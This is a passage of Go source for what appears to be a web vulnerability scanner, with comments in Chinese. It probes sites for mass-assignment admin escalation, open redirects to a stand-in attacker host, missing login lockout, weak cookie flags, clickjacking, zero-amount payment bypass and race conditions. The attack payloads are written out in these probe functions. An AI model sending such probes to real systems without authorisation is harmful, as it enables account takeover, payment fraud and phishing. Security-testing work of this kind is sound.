				detail += " Token：" + m[1] + "。"
			}
			out = append(out, LogicFinding{
				Kind: LogicJSKey, URL: u, Method: "GET",
				Title:    "JS 中硬编码密钥/凭据",
				Detail:   detail,
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	return out
}

// ---- 批量赋值（注册/改资料提权 role=admin）----
func ProbeMassAssignment(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	regPaths := []string{"/api/auth/register", "/api/register", "/register", "/api/user/register", "/api/account/register", "/signup"}
	for _, p := range regPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		body := `{"username":"jw_probe_massassign","password":"JwProbe@2024!","email":"jw_probe@test.com","role":"admin","isAdmin":true,"type":"admin"}`
		resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == 200 || resp.StatusCode == 201 {
			if !reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
				if regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*(0|200)|"status"\s*:\s*(0|200)|注册成功|创建成功|"id"\s*:)`).MatchString(rb) {
					// 只看「创建成功」不够：多数框架会静默丢弃未知字段，
					// 响应 `{"id":"...","email":"...","name":"..."}` 只证明注册可用，
					// 完全没证明 role=admin 被接受。生产上 www.zgyun.com.cn:3000
					// 就是这样被误报成 critical 的。
					// 必须响应回显提权字段且值是管理员语义，才算提权成立。
					if !massAssignEscalationProven(rb) {
						continue
					}
					out = append(out, LogicFinding{
						Kind: LogicMassAssign, URL: u, Method: "POST",
						Title:    "批量赋值提权（注册接口 role=admin）",
						Detail:   "注册接口接受 role=admin 等提权参数，且响应回显了提权后的身份字段，确认成功创建管理员账号。可注册管理员接管系统。",
						Severity: "critical", StatusCode: resp.StatusCode,
						Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json"}), Response: formatLogicResponse(resp),
					})
					break
				}
			}
		}
	}
	return out
}

// massAssignEscalationProven 判断响应是否**回显了提权后的身份**。
//
// 要求响应里出现提权字段（role / isAdmin / type / level / permission /
// authority / group）且值是管理员语义。仅仅回显 id/email/name 只说明
// 「账号创建成功」，不能证明 role=admin 被服务端接受。
func massAssignEscalationProven(body string) bool {
	if body == "" {
		return false
	}
	for _, m := range reEscalationField.FindAllStringSubmatch(body, -1) {
		if len(m) < 3 {
			continue
		}
		val := m[2]
		// 布尔真值直接算提权（isAdmin:true）
		if strings.EqualFold(strings.TrimSpace(val), "true") {
			return true
		}
		if reAdminSemantic.MatchString(val) {
			return true
		}
	}
	return false
}

// reEscalationField 匹配「提权字段 : 管理员语义值」。
// 覆盖布尔真值、字符串 admin/root/superuser、角色数组里的 admin。
var reEscalationField = regexp.MustCompile(`(?i)"(role|roles|isAdmin|is_admin|admin|type|userType|user_type|level|permission|authority|authorities|group|groups)"\s*:\s*(\[[^\]]*\]|"[^"]*"|true|false|[0-9]+)`)

// 值侧再判一次管理员语义
var reAdminSemantic = regexp.MustCompile(`(?i)(admin|root|superuser|super_user|manager|owner|administrator)`)

// ---- 开放重定向 ----
//
// 判定口径（修正前是误报）：原实现只要 Location 里正则匹配到 evil-attacker 就报。
// 但「/api/redirecthttps:/evil-attacker.example」这种是 payload 被拼进了**路径**，
// Location 仍是同站相对路径，浏览器不会跳出去——生产上 16 条 open_redirect
// 里有这类样本，它不是开放重定向。
//
// 真正的开放重定向要求 Location 指向**外部主机**：绝对 URL 的 host 是我们控制的
// 域名，或协议相对 URL（//host）——后者浏览器同样会当成外部跳转。相对路径一律不认。
func ProbeOpenRedirect(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	const evilHost = "evil-attacker.example"
	for _, p := range []string{"/api/redirect", "/api/redirect?url=", "/redirect", "/redirect?url=", "/api/next", "/api/return", "/api/callback?url="} {
		if ctx.Err() != nil {
			break
		}
		u := origin + p + "https://" + evilHost
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode < 300 || resp.StatusCode >= 400 {
			continue
		}
		loc := strings.TrimSpace(resp.Headers.Get("Location"))
		if loc == "" {
			continue
		}
		if !locationPointsToHost(loc, evilHost) {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicOpenRedirect, URL: u, Method: "GET",
			Title:    "开放重定向",
			Detail:   "端点接受外部 URL 参数并重定向到外部站点，可用于钓鱼/凭据窃取。Location: " + loc,
			Severity: "medium", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// locationPointsToHost 判断重定向目标是否真的指向外部主机 wantHost。
//
// 只认两种形态：绝对 URL（scheme://host/...）且 host 命中；协议相对 URL（//host/...）。
// 相对路径（/api/redirecthttps:/evil-attacker.example）里即使出现了目标域名，
// 浏览器也不会跳出当前站点，不构成开放重定向。
func locationPointsToHost(loc, wantHost string) bool {
	loc = strings.TrimSpace(loc)
	if loc == "" {
		return false
	}
	// 协议相对：//host/path —— 浏览器按当前 scheme 补全后跳到 host。
	if strings.HasPrefix(loc, "//") {
		u, err := url.Parse("http:" + loc)
		if err != nil || u.Host == "" {
			return false
		}
		return strings.EqualFold(u.Hostname(), wantHost)
	}
	u, err := url.Parse(loc)
	if err != nil {
		return false
	}
	// 相对路径（含 /path、path、?query）一律不认：host 为空，浏览器留在本站。
	if u.Host == "" {
		return false
	}
	return strings.EqualFold(u.Hostname(), wantHost)
}

// ---- 账号锁定缺失（无限爆破）----
func ProbeLockoutBypass(ctx context.Context, client *DeepClient, loginURL string, opts LogicOptions) (LogicFinding, bool) {
	if !logicAuthPath.MatchString(loginURL) {
		return LogicFinding{}, false
	}
	locked := false
	for i := 0; i < 5; i++ {
		if ctx.Err() != nil {
			break
		}
		body := "username=jw_probe_lockout&password=wrong_password_" + strconv.Itoa(i)
		resp := client.Do(ctx, DeepRequest{Method: "POST", URL: loginURL, Body: body, BodyType: "form", Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
			continue
		}
		if regexp.MustCompile(`(?i)(账号锁定|账户锁定|密码错误次数过多|account locked|too many attempts|locked|suspend|freeze|blocked|尝试次数超限|已被锁定|锁定)`).MatchString(rb) {
			locked = true
			break
		}
	}
	if !locked {
		return LogicFinding{
			Kind: LogicLockoutBypass, URL: loginURL, Method: "POST",
			Title:    "账号锁定缺失（无限爆破）",
			Detail:   "登录接口连续 5 次错误密码无锁定提示，存在无限暴力破解风险。配合弱口令字典可直接爆破密码。",
			Severity: "high", StatusCode: 200,
			Request: formatLogicRequest(DeepRequest{Method: "POST", URL: loginURL, Body: "username=jw_probe_lockout&password=wrong", BodyType: "form"}),
		}, true
	}
	return LogicFinding{}, false
}

// ---- Cookie 安全属性缺失 ----
func ProbeCookieAttr(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: origin, Timeout: opts.Timeout})
	for _, sc := range resp.Headers.Values("Set-Cookie") {
		if regexp.MustCompile(`(?i)^(session|sess|sid|token|jwt|PHPSESSID|jsessionid|asp\.net_sessionid|connect\.sid|wordpress_logged_in|laravel_session|ssid|uid|auth)`).MatchString(sc) {
			if !regexp.MustCompile(`(?i)httponly`).MatchString(sc) {
				out = append(out, LogicFinding{
					Kind: LogicCookieAttr, URL: origin, Method: "GET",
					Title:    "Cookie 缺 HttpOnly 标志",
					Detail:   "会话 Cookie 未设 HttpOnly，JS 可读取，存在 XSS 窃取会话风险。Cookie: " + sc,
					Severity: "medium", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: "GET", URL: origin}), Response: formatLogicResponse(resp),
				})
				return out
			}
			if !regexp.MustCompile(`(?i)secure`).MatchString(sc) && regexp.MustCompile(`(?i)^(session|sess|sid|token|jwt|PHPSESSID|jsessionid|connect\.sid|wordpress|laravel)`).MatchString(sc) {
				out = append(out, LogicFinding{
					Kind: LogicCookieAttr, URL: origin, Method: "GET",
					Title:    "Cookie 缺 Secure 标志",
					Detail:   "会话 Cookie 未设 Secure 标志，HTTP 明文传输可被窃取。Cookie: " + sc,
					Severity: "medium", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: "GET", URL: origin}), Response: formatLogicResponse(resp),
				})
				return out
			}
		}
	}
	return out
}

// ---- 缺失安全头 ----
//
// 判定口径（修正前是噪音源）：原实现「缺 CSP/HSTS/X-Frame-Options 中任意 2 个」就报
// medium。这条规则有三个问题：
//  1. HSTS 只在 HTTPS 下有意义，对 http:// 站点报「缺 HSTS」是错的；
//  2. X-Frame-Options 与 CSP 的 frame-ancestors 是等效防护，只看前者会漏判已有
//     frame-ancestors 的站点；
//  3. 缺 CSP 的站点满大街都是，混进「逻辑漏洞」列表会淹没真正的高危项——
//     生产上 77 条，占 logic findings 的 12.6%。
//
// 收紧为：只报**真正可被点击劫持**的情况——既没有 X-Frame-Options 也没有
// CSP frame-ancestors，页面确实能被第三方 iframe 嵌入。这才是可利用的风险，
// 且 severity 降为 low（配置类，不是逻辑漏洞）。
func ProbeSecHeaders(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: origin, Timeout: opts.Timeout})
	if resp.StatusCode != 200 {
		return out
	}
	// 点击劫持：X-Frame-Options 与 CSP frame-ancestors 任一存在即视为已防护。
	if resp.Headers.Get("X-Frame-Options") != "" {
		return out
	}
	if csp := resp.Headers.Get("Content-Security-Policy"); csp != "" &&
		regexp.MustCompile(`(?i)frame-ancestors\s+[^;]+`).MatchString(csp) {
		return out
	}
	// 只在 HTTPS 站点才谈 HSTS；对 http:// 站点报缺 HSTS 没有意义。
	var missing []string
	missing = append(missing, "X-Frame-Options/CSP frame-ancestors")
	if strings.HasPrefix(origin, "https://") && resp.Headers.Get("Strict-Transport-Security") == "" {
		missing = append(missing, "HSTS")
	}
	if resp.Headers.Get("Content-Security-Policy") == "" {
		missing = append(missing, "CSP")
	}
	out = append(out, LogicFinding{
		Kind: LogicSecHeaders, URL: origin, Method: "GET",
		Title: "缺失点击劫持防护（可被 iframe 嵌入）",
		Detail: "响应既无 X-Frame-Options 也无 CSP frame-ancestors，页面可被第三方站点通过 iframe 嵌入，" +
			"配合社工可实施点击劫持。同时缺失：" + strings.Join(missing, ", ") + "。",
		Severity: "low", StatusCode: resp.StatusCode,
		Request: formatLogicRequest(DeepRequest{Method: "GET", URL: origin}), Response: formatLogicResponse(resp),
	})
	return out
}

// ---- 支付逻辑绕过 ----
func ProbePaymentLogic(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	payPaths := []string{"/api/pay", "/api/payment", "/api/order/pay", "/api/checkout", "/pay", "/api/charge", "/api/transaction"}
	for _, p := range payPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		for _, amount := range []string{"0", "-1", "0.01"} {
			body := fmt.Sprintf(`{"amount":%s,"price":%s,"quantity":1,"total":%s}`, amount, amount, amount)
			resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout})
			rb := decodeUnicode(resp.Body)
			if resp.StatusCode == 200 && !reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
				if regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*0|"status"\s*:\s*"success"|支付成功|订单成功|下单成功)`).MatchString(rb) {
					out = append(out, LogicFinding{
						Kind: LogicPaymentLogic, URL: u, Method: "POST",
						Title:    "支付逻辑绕过（金额=0）",
						Detail:   fmt.Sprintf("支付接口金额传 %s 仍返回成功，存在支付逻辑绕过。可零元购买。", amount),
						Severity: "critical", StatusCode: resp.StatusCode,
						Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json"}), Response: formatLogicResponse(resp),
					})
					return out
				}
			}
		}
	}
	return out
}

// ---- 并发竞态条件 ----
func ProbeRaceCondition(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	// 原实现无条件对 /api/balance、/api/coupon/use 等端点并发 POST
	// {"action":"consume","amount":1}，只要 5 个都返回 200 就报 critical：
	//   - 没有基线：端点本来就公开（甚至不存在、返回统一 200）也会报；
	//   - 没有验证状态真的变了：200 只说明请求被受理，不等于余额/库存被扣；
	//   - 会真的向生产目标发扣减请求，有副作用。
	//
	// 现在默认关闭，需要显式开启 AllowStatefulProbes；开启后仍要求三重证据：
	// 基线（无凭据）被拒 + 每个响应带明确成功标志 + 响应间出现不同的状态标识。
	if !opts.AllowStatefulProbes {
		return out
	}
	// 并发请求必须携带会话，否则「基线被拒」和「并发成功」是同一类请求，
	// 永远证明不了鉴权后的并发行为——原实现全程不带凭据，等于自己跟自己对拍。
	session, token := opts.HighPrivCookie, opts.HighPrivToken
	if session == "" && token == "" {
		session, token = opts.LowPrivCookie, opts.LowPrivToken
	}
	if session == "" && token == "" {
		return out // 拿不到会话就无法区分「鉴权通过」与「本来就公开」
	}
	const raceBody = `{"action":"consume","amount":1}`
	for _, p := range []string{"/api/balance", "/api/stock", "/api/coupon/use", "/api/points/redeem", "/api/limit"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		// 基线：不带凭据必须被拒绝，否则说明端点不需要鉴权，并发成功没有意义。
		base := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: raceBody, BodyType: "json", Timeout: opts.Timeout})
		if !baselineExplicitlyDenies(base) {
			continue
		}
		var wg sync.WaitGroup
		results := make([]DeepResponse, 5)
		for i := 0; i < 5; i++ {
			wg.Add(1)
			go func(idx int) {
				defer wg.Done()
				req := DeepRequest{Method: "POST", URL: u, Body: raceBody, BodyType: "json", Timeout: opts.Timeout}
				applyLogicAuth(&req, session, token)
				results[idx] = client.Do(ctx, req)
			}(i)
		}
		wg.Wait()
		successCount := 0
		stateVals := map[string]string{}
		for _, r := range results {
			rb := decodeUnicode(r.Body)
			if r.StatusCode != 200 || reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
				continue
			}
			// 只有明确成功标志才算这次扣减真的生效。
			if !reExplicitSuccess.MatchString(rb) && !reNonNullToken.MatchString(rb) {
				continue
			}
			successCount++
			// 记录状态标识（余额/订单号/流水号），用于证明各请求产生了独立状态变更。
			for _, m := range reStateValue.FindAllStringSubmatch(rb, -1) {
				if len(m) > 2 && !rePlaceholderValue.MatchString(m[2]) {
					stateVals[m[2]] = m[1]
				}
			}
		}
		// 5 个都成功，且至少出现两个不同的状态标识——说明并发请求各自落了一笔
		// 独立变更，而不是同一个响应被重复读了 5 次。
		if successCount < 5 || len(stateVals) < 2 {
			continue
		}
		names := make([]string, 0, len(stateVals))
		for v, k := range stateVals {
			names = append(names, k+"="+v)
		}
		out = append(out, LogicFinding{
			Kind: LogicRaceCondition, URL: u, Method: "POST",
			Title: "并发竞态条件（余额/库存超扣）",
			Detail: fmt.Sprintf(
				"端点要求鉴权（无凭据基线被拒绝），携带同一会话的 5 个并发扣减请求全部返回成功标志，且产生 %d 个不同的状态标识（%s），说明并发请求各自落了一笔独立变更，余额/库存/优惠券可能被超扣。注：这是间接证据，未比对扣减前后的余额差值，需人工确认。",
				len(stateVals), strings.Join(names, ", ")),
			Severity: "high", StatusCode: 200,
			Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: raceBody, BodyType: "json"}),
		})
		break
	}
	return out
}
